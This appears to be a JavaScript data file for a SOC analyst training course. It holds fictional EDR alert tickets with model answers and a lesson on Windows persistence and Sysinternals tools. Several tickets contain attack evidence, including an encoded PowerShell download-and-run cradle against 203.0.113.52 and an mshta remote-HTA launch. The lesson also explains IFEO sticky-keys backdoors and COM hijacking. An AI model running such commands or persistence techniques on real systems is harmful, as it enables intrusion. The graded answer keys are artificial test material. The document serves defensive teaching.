window.SOC_addTechniques([
  { id: 'T1546.003', name: 'T1546.003 Event Triggered Execution: Windows Management Instrumentation Event Subscription' },
  { id: 'T1218.005', name: 'T1218.005 System Binary Proxy Execution: Mshta' },
  { id: 'T1218.011', name: 'T1218.011 System Binary Proxy Execution: Rundll32' },
  { id: 'T1036.005', name: 'T1036.005 Masquerading: Match Legitimate Resource Name or Location' },
  { id: 'T1036.003', name: 'T1036.003 Masquerading: Rename Legitimate Utilities' },
  { id: 'T1560.001', name: 'T1560.001 Archive Collected Data: Archive via Utility' },
  { id: 'T1543.003', name: 'T1543.003 Create or Modify System Process: Windows Service' },
  { id: 'T1547.001', name: 'T1547.001 Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder' },
  { id: 'T1021.006', name: 'T1021.006 Remote Services: Windows Remote Management' },
  { id: 'T1021.002', name: 'T1021.002 Remote Services: SMB/Windows Admin Shares' },
  { id: 'T1569.002', name: 'T1569.002 System Services: Service Execution' },
  { id: 'T1078.002', name: 'T1078.002 Valid Accounts: Domain Accounts' },
  { id: 'T1003.001', name: 'T1003.001 OS Credential Dumping: LSASS Memory' },
  { id: 'T1003', name: 'T1003 OS Credential Dumping' },
  { id: 'T1021', name: 'T1021 Remote Services' },
  { id: 'T1036', name: 'T1036 Masquerading' },
  { id: 'T1053', name: 'T1053 Scheduled Task/Job' },
  { id: 'T1059', name: 'T1059 Command and Scripting Interpreter' },
  { id: 'T1218', name: 'T1218 System Binary Proxy Execution' },
  { id: 'T1543', name: 'T1543 Create or Modify System Process' },
  { id: 'T1546', name: 'T1546 Event Triggered Execution' },
  { id: 'T1547', name: 'T1547 Boot or Logon Autostart Execution' },
  { id: 'T1560', name: 'T1560 Archive Collected Data' },
  { id: 'T1569', name: 'T1569 System Services' }
]);

window.SOC_addAlerts([
  { id: 'w7-queue', week: 7, title: 'Engineering EDR detections (Tuesday)', note: 'Tuesday 2027-02-23, 10:00 CST. Ten Kestrel EDR detections raised on the Engineering hosts and KST-FS-01 since Friday. Use the Investigate buttons to open each one in Kestrel EDR (Engineering fleet). Model answers are shown after each submission.' }
], [
{
  id: 'KST-7101', set: 'w7-queue', time: '2027-02-19 20:40 CST', source: 'Kestrel EDR (Microsoft Defender)', toolSeverity: 'Low',
  title: 'Threat quarantined on Engineering desktop (remediated)',
  context: [['Host', 'KST-ENG-WS-015 (10.10.30.65, Engineering desktop, user fhale)'], ['Detection', 'Trojan:Win64/Malgent!MSR'], ['Asset criticality', 'Standard']],
  evidence: `20:40:16 CST  Microsoft Defender event 1117 (action taken)
  Threat:  Trojan:Win64/Malgent!MSR
  Path:    C:\\ProgramData\\WinSvc\\svch0st.exe
  Action:  Quarantine     Result: Success
EDR remediation status: Remediated, no further action required`,
  pivots: [['User', 'fhale was not logged on. The desktop sat at the lock screen overnight on Friday.'], ['Change calendar', 'No change scheduled for KST-ENG-WS-015 or the Engineering desktops this week.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7101' }, { label: 'Timeline of KST-ENG-WS-015', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-ENG-WS-015', tab: 'timeline' }, { label: 'Search the fleet for svch0st.exe', tool: 'edr', scenario: 'w07-eng-fleet', view: 'search', q: 'svch0st.exe' }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1078.002', 'T1078', 'T1021.002', 'T1021', 'T1569.002', 'T1569', 'T1543.003', 'T1543', 'T1036.005', 'T1036'], escalate: true },
  explain: 'The tool calls it remediated, and for the file it is. The timeline tells the rest: at 02:39:58 UTC (20:39:58 CST) KESTREL\\adm_jsmith logged on over the network with NTLM from 10.10.30.57, which is KST-ENG-WS-007, Monday\'s compromised desktop. The file was written over SMB, and at 02:40:12 UTC a service named WinDefendSvcHost was registered to run it. Defender caught the file four seconds later, but the service is still configured and an attacker holds a privileged IT account. Under the Kestrel standard a compromised privileged account is P1: true positive, escalate. This is the hidden high in the queue.'
},
{
  id: 'KST-7102', set: 'w7-queue', time: '2027-02-22 07:19 CST', source: 'Kestrel EDR', toolSeverity: 'Medium',
  title: 'PowerShell with an encoded command started by the Task Scheduler service',
  context: [['Host', 'KST-ENG-WS-007 (10.10.30.57, Engineering desktop, user bwells)'], ['Process', 'powershell.exe, NT AUTHORITY\\SYSTEM'], ['Asset criticality', 'Standard']],
  evidence: `07:19:05 CST  svchost.exe (-k netsvcs -p -s Schedule) -> powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...
07:19:08 CST  powershell.exe -> outbound TCP 443 (connection still open)`,
  pivots: [['Related case', 'Marcus Chen opened the KST-ENG-WS-007 investigation Monday at 08:31 CST after a High alert on rundll32.exe on the same host.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7102' }, { label: 'Storyline at PID 6904', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-ENG-WS-007', tab: 'tree', pid: 6904 }, { label: 'Decode the command (CyberChef)', tool: 'decoder', scenario: 'scratch' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1053.005', 'T1053', 'T1059.001', 'T1059'], escalate: true },
  explain: 'The parent is the svchost.exe instance that hosts the Task Scheduler, so a scheduled task started this at boot. The Base64 decodes (UTF-16LE) to IEX (New-Object Net.WebClient).DownloadString(\'https://203.0.113.52/s\'), a download-and-run cradle against the same IP as Monday\'s rundll32 beacon. It is the \\Microsoft\\Windows\\Maintenance\\WinSAT_Refresh task from Monday. Nothing in this ticket involves a privileged account: it is confirmed malware on one standard user\'s host, which the Kestrel standard rates P2. True positive, P2, escalated and linked to Marcus\'s case so the tickets are worked as one incident. Once linked, the incident as a whole carries the P1 from KST-7101.'
},
{
  id: 'KST-7103', set: 'w7-queue', time: '2027-02-22 07:10 CST', source: 'Kestrel EDR', toolSeverity: 'Low',
  title: 'Unsigned service listening for inbound connections',
  context: [['Host', 'KST-ENG-WS-013 (10.10.30.63, Engineering desktop, user egrant)'], ['Process', 'hclm.exe, NT AUTHORITY\\SYSTEM'], ['Asset criticality', 'Standard']],
  evidence: `07:10:57 CST  services.exe -> "C:\\Program Files\\HydroCalc\\License\\hclm.exe" -service
Signer:      (Not verified) HydroCalc Software
Listening:   0.0.0.0:27000/tcp`,
  pivots: [['Kestrel software list (Engineering)', 'HydroCalc 4.2, pump hydraulics package: approved. The vendor does not code-sign its license manager, hclm.exe.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7103' }, { label: 'Storyline of KST-ENG-WS-013', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-ENG-WS-013', tab: 'tree' }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1543.003', 'T1543'], escalate: false },
  explain: 'Unsigned is a reason to look, not a verdict. hclm.exe runs from the HydroCalc install folder, services.exe starts it at boot, and the hash pivot shows the same file running on all nine Engineering workstations, which is what deployed software looks like. It is on the approved list. Benign true positive, P4. Suggest a tuning exception for this hash and path only, so a different unsigned binary in the same folder would still alert.'
},
{
  id: 'KST-7104', set: 'w7-queue', time: '2027-02-22 07:17 CST', source: 'Kestrel EDR', toolSeverity: 'High',
  title: 'mshta.exe started by WmiPrvSE.exe with a remote URL',
  context: [['Host', 'KST-ENG-WS-011 (10.10.30.61, Engineering desktop, user dkim)'], ['Process', 'mshta.exe, NT AUTHORITY\\SYSTEM'], ['Asset criticality', 'Standard']],
  evidence: `07:17:41 CST  WmiPrvSE.exe -> C:\\Windows\\System32\\mshta.exe http://203.0.113.52/u.hta
             4 minutes 22 seconds after the host booted`,
  pivots: [['User', 'dkim says the PC was slow to start Monday morning and nothing else was unusual.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7104' }, { label: 'Persistence on KST-ENG-WS-011', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-ENG-WS-011', tab: 'persistence' }, { label: 'Pivot on 203.0.113.52', tool: 'edr', scenario: 'w07-eng-fleet', view: 'pivot', kind: 'ip', v: '203.0.113.52' }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1546.003', 'T1546', 'T1218.005', 'T1218'], escalate: true },
  explain: 'mshta.exe running an HTA from a URL is a LOLBin pattern, and WmiPrvSE.exe as the parent means a WMI event consumer launched it. The Persistence tab shows the WinUpdMonitor subscription, the same one found on KST-ENG-WS-007 on Monday, registered at 02:16 UTC on 2027-02-20, two minutes after adm_jsmith logged on from 10.10.30.57. The IP pivot ties 203.0.113.52 to three hosts. This ticket\'s own evidence shows the attacker using a privileged IT account (adm_jsmith from bwells\'s desktop, over NTLM, outside any change) to plant malware, and the Kestrel standard rates a confirmed privileged account compromise P1. True positive, P1, escalated into the same incident as KST-7101.'
},
{
  id: 'KST-7105', set: 'w7-queue', time: '2027-02-22 10:14 CST', source: 'Kestrel EDR', toolSeverity: 'Medium',
  title: 'Remote PowerShell session opened by an administrative account',
  context: [['Account', 'KESTREL\\adm_jsmith (IT operations admin)'], ['Hosts', 'KST-ENG-WS-013, then three more Engineering hosts within four minutes'], ['Asset criticality', 'Standard']],
  evidence: `10:14:28 CST  KST-ENG-WS-013  4624 logon type 3 (Kerberos) from 10.10.40.12, inbound TCP 5985
10:14:29 CST  svchost.exe (-k DcomLaunch -p) -> wsmprovhost.exe -Embedding   user KESTREL\\adm_jsmith`,
  pivots: [['Change calendar', 'CHG-2294: "February patch compliance check of Engineering PCs with Invoke-Command and Get-HotFix", approved, 2027-02-22 10:00 to 11:00 CST, owner jsmith, run from KST-IT-WS-002.'], ['Asset inventory', '10.10.40.12 is KST-IT-WS-002, Jordan Smith\'s admin workstation.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7105' }, { label: 'Search every adm_jsmith logon', tool: 'edr', scenario: 'w07-eng-fleet', view: 'search', q: 'type:logon AND action:logon AND user:*adm_jsmith' }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1021.006', 'T1021'], escalate: false },
  explain: 'Remote PowerShell from an admin account is what an intruder with stolen credentials does, which is why the rule exists. This activity matches CHG-2294: source KST-IT-WS-002, Kerberos, inside the window, four hosts, and short wsmprovhost.exe sessions with no child processes. Benign true positive, P4, cite CHG-2294. The same search also shows the contrast: the attacker\'s logons with this account came from 10.10.30.57 over NTLM between 02:13 and 02:40 UTC on Saturday, outside any change. This session is legitimate; the account is not safe, and its reset belongs in the coordinated containment plan.'
},
{
  id: 'KST-7106', set: 'w7-queue', time: '2027-02-22 14:02 CST', source: 'Kestrel EDR', toolSeverity: 'High',
  title: 'Possible credential dumping: process opened lsass.exe with memory read access',
  context: [['Host', 'KST-LT-0261 (10.10.30.161, Engineering laptop, user mtorres)'], ['Asset criticality', 'Standard']],
  evidence: `14:02:14 CST  Source process PID 5380 opened lsass.exe (PID 836)
Granted access: 0x1410 (PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_QUERY_INFORMATION | PROCESS_VM_READ)`,
  pivots: [['User', 'mtorres was in a design review in Conference Room B from 13:30 to 15:00 CST; the laptop was docked at the desk.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7106' }, { label: 'Storyline at PID 5380', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-LT-0261', tab: 'tree', pid: 5380 }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1003.001', 'T1003'], escalate: false },
  explain: 'The rule fires on any handle to LSASS with memory read rights, and that access really happened. The source is MsMpEng.exe, the Microsoft Defender engine, running as a service from its signed platform folder since boot, and the call trace runs through mpengine.dll in the Defender definitions folder: antivirus scanning memory, which is expected. The rule fired correctly on real activity that is authorized, so this is a benign true positive, P4 (no credentials were taken). Raise a tuning request that excludes the signed Defender engine by path and signer, not by process name alone, because attackers name their tools MsMpEng.exe too.'
},
{
  id: 'KST-7107', set: 'w7-queue', time: '2027-02-23 02:18 CST', source: 'Kestrel EDR', toolSeverity: 'Medium',
  title: 'Possible masquerading: Microsoft-named binary running from an unusual Windows folder',
  context: [['Host', 'KST-ENG-WS-020 (10.10.30.70, Engineering desktop, user hyoung)'], ['Asset criticality', 'Standard']],
  evidence: `02:18:04 CST  C:\\Windows\\WinSxS\\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.22631.4890_none_7d3f9a2c1b5e4f60\\TiWorker.exe -Embedding
User: NT AUTHORITY\\SYSTEM`,
  pivots: [['Maintenance', 'Kestrel workstations run Windows automatic maintenance between 02:00 and 04:00 CST.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7107' }, { label: 'Search the fleet for TiWorker.exe', tool: 'edr', scenario: 'w07-eng-fleet', view: 'search', q: 'type:process AND image:TiWorker.exe' }],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1036.005', 'T1036'], escalate: false },
  explain: 'TiWorker.exe, the Windows Modules Installer Worker, normally runs from the servicing stack folder under C:\\Windows\\WinSxS, started through the DcomLaunch svchost, and is signed by Microsoft Windows. The search shows it on six Engineering hosts during the overnight maintenance window, each writing to CBS.log. The rule treats WinSxS as an unusual folder, but that is where this binary belongs, so the masquerading the alert claims never happened: false positive (the detection logic is wrong), P4. Tune the rule to allow Microsoft-signed binaries under WinSxS rather than excluding the whole folder.'
},
{
  id: 'KST-7108', set: 'w7-queue', time: '2027-02-23 08:07 CST', source: 'Kestrel EDR', toolSeverity: 'Medium',
  title: 'Newly seen executable launched by SYSTEM from a GUID-named folder',
  context: [['Host', 'KST-ENG-WS-005 (10.10.30.21, Engineering desktop, user kortiz)'], ['Asset criticality', 'Standard']],
  evidence: `08:07:32 CST  "C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\Install\\{9D3A6A3A-BB49-4E1B-9A7C-19C10327428E}\\MicrosoftEdge_X64_133.0.3065.92.exe" --msedge --channel=stable --system-level --verbose-logging
First seen in Kestrel: today`,
  pivots: [],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7108' }, { label: 'Storyline of KST-ENG-WS-005', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-ENG-WS-005', tab: 'tree', pid: 7112 }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none'], escalate: false },
  explain: 'The file really is new and really ran from a GUID folder, so the rule worked. It is the Microsoft Edge updater installing version 133.0.3065.92: the parent is MicrosoftEdgeUpdate.exe /ua /installsource scheduler, started by the Task Scheduler, and both files are signed by Microsoft Corporation. The hash pivot shows the same installer on all nine Engineering workstations within about 40 minutes. Benign true positive, P4. A tuning exception for Microsoft-signed children of MicrosoftEdgeUpdate.exe keeps this out of the queue.'
},
{
  id: 'KST-7109', set: 'w7-queue', time: '2027-02-23 09:11 CST', source: 'Kestrel EDR', toolSeverity: 'High',
  title: 'Archiver creating a password-protected archive from a file share',
  context: [['Host', 'KST-FS-01 (10.20.2.20, file server)'], ['Process', 'r.exe, NT AUTHORITY\\SYSTEM'], ['Asset criticality', 'Critical (file server)']],
  evidence: `09:11:02 CST  r.exe started with a RAR "add" command and a header-encryption password switch (-hp)
Reading:      D:\\Shares\\Engineering\\Drawings\\...
Writing:      an archive under C:\\ProgramData`,
  pivots: [['Change calendar', 'No backup, migration or archive job is scheduled for the Engineering share.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7109' }, { label: 'Storyline of KST-FS-01', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-FS-01', tab: 'tree', pid: 6132 }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1560.001', 'T1560', 'T1036.003', 'T1036.005', 'T1036', 'T1543.003', 'T1543'], escalate: true },
  explain: 'r.exe is a renamed RAR command-line tool (T1036.003, Rename Legitimate Utilities). It is validly signed by its vendor, a reminder that a signature does not make activity benign. It is compressing the Engineering drawings share into C:\\ProgramData\\WinSvc\\d.rar with header encryption, so even the file names inside are hidden. Its grandparent is svch0st.exe, the unsigned service with a Windows-like name installed at 02:31 UTC on Saturday, and a dir in the Remote Shell shows the archive past 6 GB. This is staging for data theft from a critical server: true positive, P1, escalate now. Do not kill it yourself; stopping it is the incident lead\'s containment decision.'
},
{
  id: 'KST-7110', set: 'w7-queue', time: '2027-02-23 09:41 CST', source: 'Kestrel EDR', toolSeverity: 'Low',
  title: 'New Run key value for a program in a user-writable folder',
  context: [['Host', 'KST-ENG-WS-018 (10.10.30.68, Engineering desktop, user gpatel)'], ['Asset criticality', 'Standard']],
  evidence: `09:41:20 CST  HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
  Value: FlowSimTray
  Data:  "C:\\Users\\gpatel\\AppData\\Local\\Programs\\FlowSim\\FlowSimTray.exe" /minimized`,
  pivots: [['Software request', 'REQ-6120: FlowSim Viewer 2.4 for gpatel, approved by Engineering IT on 2027-02-22. The installer is published on the approved software share \\\\KST-FS-01\\Software$\\Approved\\FlowSim.'], ['User', 'gpatel, called on the extension listed in the directory, confirms installing FlowSim Viewer at about 09:40.']],
  links: [{ label: 'Open the detection in Kestrel EDR', tool: 'edr', scenario: 'w07-eng-fleet', view: 'det', id: 'DET-7110' }, { label: 'Persistence on KST-ENG-WS-018', tool: 'edr', scenario: 'w07-eng-fleet', view: 'host', host: 'KST-ENG-WS-018', tab: 'persistence' }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1547.001', 'T1547'], escalate: false },
  explain: 'A new Run key is how most persistence starts, so the rule is right to fire. The EDR shows gpatel launching FlowSimViewer_Setup_2.4.1.exe from Explorer, signed by FlowSim Labs Inc., writing a signed FlowSimTray.exe and setting the value; the tray app then checked its license at license.flowsim.example. All of it matches REQ-6120 and the user\'s confirmation. Benign true positive, P4, cite REQ-6120. Compare it with MicrosoftEdgeUpdateCore on KST-ENG-WS-007: unsigned, claiming to be Microsoft, and written by a hidden PowerShell script.'
}
]);

window.SOC_WEEKS.push({
  n: 7,
  status: 'ready',
  title: 'Endpoint, EDR and Linux investigation',
  goal: 'Hunt across Windows and Linux hosts, find persistence, and build a host timeline.',
  objectives: ['1.2', '1.3'],
  tools: ['Kestrel EDR', 'Kestrel Terminal (autorunsc, sigcheck, ausearch)', 'Kestrel Search', 'CyberChef', 'SOC Console'],
  deliverable: 'Endpoint investigation timeline',
  days: [
    {
      n: 1,
      title: 'Windows host indicators and persistence',
      summary: 'Find 5 planted persistence mechanisms with Kestrel EDR, autorunsc and sigcheck in a live response shell.',
      learn: { html: `
<p>Network alerts tell you that something is talking to somewhere it should not. The endpoint tells you <em>what</em> is doing the talking, how it got there, and how it plans to survive a reboot. This week you work on the host itself. Today is Windows: where attackers hide programs so they start again automatically, the free Microsoft Sysinternals tools that expose them, and the process traits that make a senior analyst stop scrolling.</p>
<p>The scenario: early on Monday 2027-02-22 the EDR raised a High alert on <strong>KST-ENG-WS-007</strong> (10.10.30.57), the Engineering desktop of Brian Wells (<code>bwells</code>). A process called <code>rundll32.exe</code> is holding a connection to an outside IP that no other Kestrel host has ever contacted. Marcus Chen, the Tier 2 lead, has handed the host to you. You will work it the way Kestrel analysts do: in the EDR console (process tree, network, persistence and timeline) and in a live response PowerShell session on the host, with the Sysinternals command-line tools.</p>

<h4>Host indicators: what you look at on a suspect machine</h4>
<p>A <strong>host indicator</strong> (or host-based indicator of compromise) is anything on the machine itself that points to malicious activity. When you open a suspect host, you check five areas, roughly in this order:</p>
<table>
<tr><th>Area</th><th>Questions you ask</th><th>Typical evidence</th></tr>
<tr><td>Processes</td><td>What is running? Who started it? From where? With what command line?</td><td>Process tree, image path, parent, signer, user</td></tr>
<tr><td>Network</td><td>Which process talks to which IP and port?</td><td>TCPView, netstat -anob, EDR network events</td></tr>
<tr><td>Persistence</td><td>What will start again after a reboot or logon?</td><td>Autoruns, registry, tasks, services, WMI</td></tr>
<tr><td>Files</td><td>What was written recently, especially in user-writable folders?</td><td>New executables in AppData, ProgramData, Temp, Public</td></tr>
<tr><td>Accounts</td><td>Were local accounts or group memberships added?</td><td>4720, 4732 events, net localgroup administrators</td></tr>
</table>
<p>Processes and network connections are <strong>volatile</strong>: they disappear when the process exits or the host reboots. Collect them first. Persistence and files survive a reboot, so they can wait a few minutes, but they are what keeps the attacker coming back.</p>

<h4>Persistence: why it is the analyst's best friend</h4>
<p><strong>Persistence</strong> (ATT&amp;CK tactic TA0003) is any method that lets an attacker keep access across reboots, logoffs and password changes. Malware that runs only once is easy to remove by rebooting. Malware that registers itself to start every time is a long-term problem. For the defender, persistence is a gift: to survive, the attacker must write something to a place that Windows reads at startup, and those places are a short, known list. You do not need to know what the malware is to find where it hooks in.</p>

<h4>The Windows persistence locations you must know</h4>
<div class="lesson-video" data-video="w07d1-persistence"></div>
<table>
<tr><th>Mechanism</th><th>Where it lives</th><th>ATT&amp;CK</th><th>Log evidence</th></tr>
<tr><td>Run and RunOnce keys</td><td><code>HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run</code> (all users), <code>HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code> (one user), the matching <code>RunOnce</code> keys, and the <code>WOW6432Node</code> copies for 32-bit programs</td><td>T1547.001</td><td>Sysmon 13 (registry value set)</td></tr>
<tr><td>Startup folder</td><td><code>C:\\Users\\&lt;user&gt;\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup</code> and <code>C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp</code></td><td>T1547.001</td><td>Sysmon 11 (file created)</td></tr>
<tr><td>Windows service</td><td><code>HKLM\\SYSTEM\\CurrentControlSet\\Services\\&lt;name&gt;</code>, value <code>ImagePath</code></td><td>T1543.003</td><td>System 7045, Security 4697</td></tr>
<tr><td>Scheduled task</td><td>XML files in <code>C:\\Windows\\System32\\Tasks\\</code> plus registry under <code>...\\Schedule\\TaskCache</code></td><td>T1053.005</td><td>Security 4698, TaskScheduler/Operational 106</td></tr>
<tr><td>WMI event subscription</td><td>WMI repository, namespace <code>root\\subscription</code></td><td>T1546.003</td><td>Sysmon 19, 20, 21; WMI-Activity/Operational 5861</td></tr>
<tr><td>Winlogon</td><td><code>HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon</code>, values <code>Userinit</code> and <code>Shell</code></td><td>T1547.004</td><td>Sysmon 13</td></tr>
<tr><td>Image File Execution Options (IFEO)</td><td><code>HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\&lt;program.exe&gt;</code>, value <code>Debugger</code></td><td>T1546.012; T1546.008 when the target is an accessibility tool</td><td>Sysmon 13</td></tr>
<tr><td>COM hijacking</td><td><code>HKCU\\Software\\Classes\\CLSID\\{GUID}\\InprocServer32</code> overriding the same CLSID under HKLM</td><td>T1546.015</td><td>Sysmon 12, 13</td></tr>
<tr><td>DLL search-order hijacking</td><td>A malicious DLL with a legitimate name placed in a folder Windows searches before the real one</td><td>T1574.001</td><td>Sysmon 7 (image loaded)</td></tr>
</table>
<p>A few of these deserve more explanation.</p>
<p><strong>Run keys</strong> are the oldest and still the most common. Anything in an HKCU Run key starts when that user logs on and runs as that user. HKLM Run entries start for every user and need admin rights to create, so an HKLM entry tells you the attacker already had elevation. RunOnce entries delete themselves after running, so they may be gone by the time you look.</p>
<p><strong>Services</strong> start at boot, before anyone logs on, and usually run as <code>LocalSystem</code>, the most powerful account on the machine. Creating one needs admin rights. Attackers also use remote service creation to move laterally: PsExec-style tools copy a binary to the target and create a service to run it. Event 7045 in the System log ("A service was installed in the system") is one of the most valuable events on any Windows host, because legitimate service installs are rare outside patch windows.</p>
<p><strong>Scheduled tasks</strong> can run at boot, at logon, on a timer or on an event. Attackers like to hide them in the <code>\\Microsoft\\Windows\\</code> folder tree among hundreds of real tasks, with names that sound like maintenance. Event 4698 (task created) only appears if "Audit Other Object Access Events" is enabled, which is why the TaskScheduler/Operational log is a useful backup. A process started by a task normally has <code>svchost.exe</code> (the instance hosting the Schedule service, shown with <code>-s Schedule</code>) or <code>taskhostw.exe</code> as its parent.</p>
<p><strong>WMI event subscriptions</strong> are the stealthiest of the classic set. Windows Management Instrumentation (WMI) can watch for an event and react to it. A permanent subscription has three parts, all stored in the WMI repository rather than in a file or a familiar registry key:</p>
<ul>
<li><strong>Event filter</strong> (<code>__EventFilter</code>): a WQL query that defines the trigger, such as "the system has been up for 4 minutes" or "every 60 seconds".</li>
<li><strong>Event consumer</strong>: what runs. <code>CommandLineEventConsumer</code> runs a command line; <code>ActiveScriptEventConsumer</code> runs VBScript or JScript.</li>
<li><strong>Binding</strong> (<code>__FilterToConsumerBinding</code>): ties the filter to the consumer. Without a binding, nothing fires.</li>
</ul>
<p>The consumer runs as SYSTEM. A command-line consumer's process is typically a child of <code>WmiPrvSE.exe</code>, and a script consumer runs inside <code>scrcons.exe</code>. Sysmon events 19, 20 and 21 record filter, consumer and binding activity. Windows ships with a default consumer called <code>SCM Event Log Consumer</code> on many builds, which is benign. Anything else needs an owner.</p>
<p><strong>Winlogon</strong>: the <code>Userinit</code> value should be <code>C:\\Windows\\system32\\userinit.exe,</code> (with the trailing comma) and <code>Shell</code> should be <code>explorer.exe</code>. Anything appended after the comma runs at every logon.</p>
<p><strong>IFEO</strong> exists so developers can attach a debugger to a program. If <code>Debugger</code> is set for <code>notepad.exe</code>, Windows launches the debugger instead of Notepad. Attackers set it on the accessibility programs <code>sethc.exe</code> (Sticky Keys, triggered by pressing Shift five times) or <code>utilman.exe</code> (the Ease of Access button) and point it to <code>cmd.exe</code>. At the Windows logon screen, or the RDP logon screen, those programs run as SYSTEM, so the attacker gets a SYSTEM command prompt without a password.</p>
<p><strong>COM hijacking</strong>: Component Object Model (COM) objects are identified by a CLSID (a GUID). When a program loads a COM object, Windows checks <code>HKCU\\Software\\Classes\\CLSID</code> before <code>HKLM\\Software\\Classes\\CLSID</code>. A normal user can write to HKCU, so an attacker registers a CLSID that Explorer or another common program already loads, and points its <code>InprocServer32</code> at a malicious DLL. No admin rights, no new process, and the DLL loads inside a trusted program. The tell is a per-user CLSID whose DLL path is in a user-writable folder while the HKLM entry for the same CLSID points to <code>System32</code>.</p>
<p><strong>DLL search-order hijacking</strong>: when a program loads a DLL by name without a full path, Windows searches a list of folders in order, and the program's own folder comes early. If an application in a user-writable folder loads <code>version.dll</code>, an attacker can drop a malicious <code>version.dll</code> beside it. A close cousin is <strong>DLL side-loading</strong>: the attacker brings a legitimate, signed program plus a malicious DLL it is known to load. In both cases the process looks legitimate and signed; the evidence is an unsigned DLL loaded from an odd folder (Sysmon event 7).</p>

<h4>Sysinternals: the free toolkit every analyst uses</h4>
<p>Sysinternals is a set of free Microsoft utilities. Run them from a known-good copy (a USB drive or a network share the SOC controls, copied to the host through live response), never from a copy already on the suspect host's disk.</p>
<p><strong>Autoruns</strong> shows every autostart location in one place: Logon (Run keys and Startup folders), Explorer, Scheduled Tasks, Services, Drivers, WMI, Image Hijacks (IFEO), Winlogon, LSA Providers and more. Settings that matter:</p>
<ul>
<li><strong>Options, Scan Options, Verify code signatures</strong>: checks each image's digital signature. The Publisher column then reads <code>(Verified) Microsoft Windows</code> or <code>(Not verified) ...</code>. "Not verified" means the signature is missing or invalid; the company name after it is just text copied from the file's version information, which anyone can fake.</li>
<li><strong>Options, Scan Options, Check VirusTotal.com</strong>: adds a VirusTotal column showing detections over engines, such as <code>41/72</code>. Autoruns submits hashes, not files, unless you choose to upload unknown files. Do not upload a file from a live incident: the attacker can watch VirusTotal for their own sample.</li>
<li><strong>Options, Hide Microsoft Entries</strong> and <strong>Hide Windows Entries</strong>: hide entries whose image is signed by Microsoft. This cuts a list of a thousand items down to a few dozen.</li>
<li>Pink rows have no verified publisher or no description. Yellow rows point to a file that no longer exists.</li>
<li><strong>File, Compare</strong> diffs the current scan against a saved one from a known-good build.</li>
</ul>
<p>The command-line version, <code>autorunsc64.exe</code>, is what EDR live response and Velociraptor run:</p>
<pre class="data">autorunsc64.exe -accepteula -a * -c -h -s -v -vt &gt; C:\\IR\\KST-ENG-WS-007-autoruns.csv
  -a *   all entry types        -c  CSV output         -h  file hashes
  -s     verify signatures      -v  query VirusTotal   -vt accept VirusTotal terms
  -m     hide Microsoft-signed entries (use with care, see below)</pre>
<div class="callout"><strong>Analyst tip:</strong> "Hide Microsoft entries" hides the entry when the <em>image</em> is Microsoft-signed. A scheduled task that runs <code>powershell.exe -enc ...</code>, a WMI consumer that runs <code>mshta.exe http://...</code>, or an IFEO debugger set to <code>cmd.exe</code> all have Microsoft-signed images. With the filter on, they vanish. Always review Tasks, WMI, Image Hijacks and Winlogon with the filter off and read the Launch String, not just the image.</div>
<p><strong>Process Explorer</strong> is Task Manager for investigators. The tree view shows parent and child. Add the Verified Signer and Command Line columns, and turn on Options, Verify Image Signatures. Default colors: pink for services, light blue for processes running as the same account as Process Explorer, purple for packed or compressed images (a common malware trait). Double-click a process for its image path, parent, command line, TCP/IP connections and printable strings. Options, VirusTotal.com adds a detection column for every running image.</p>
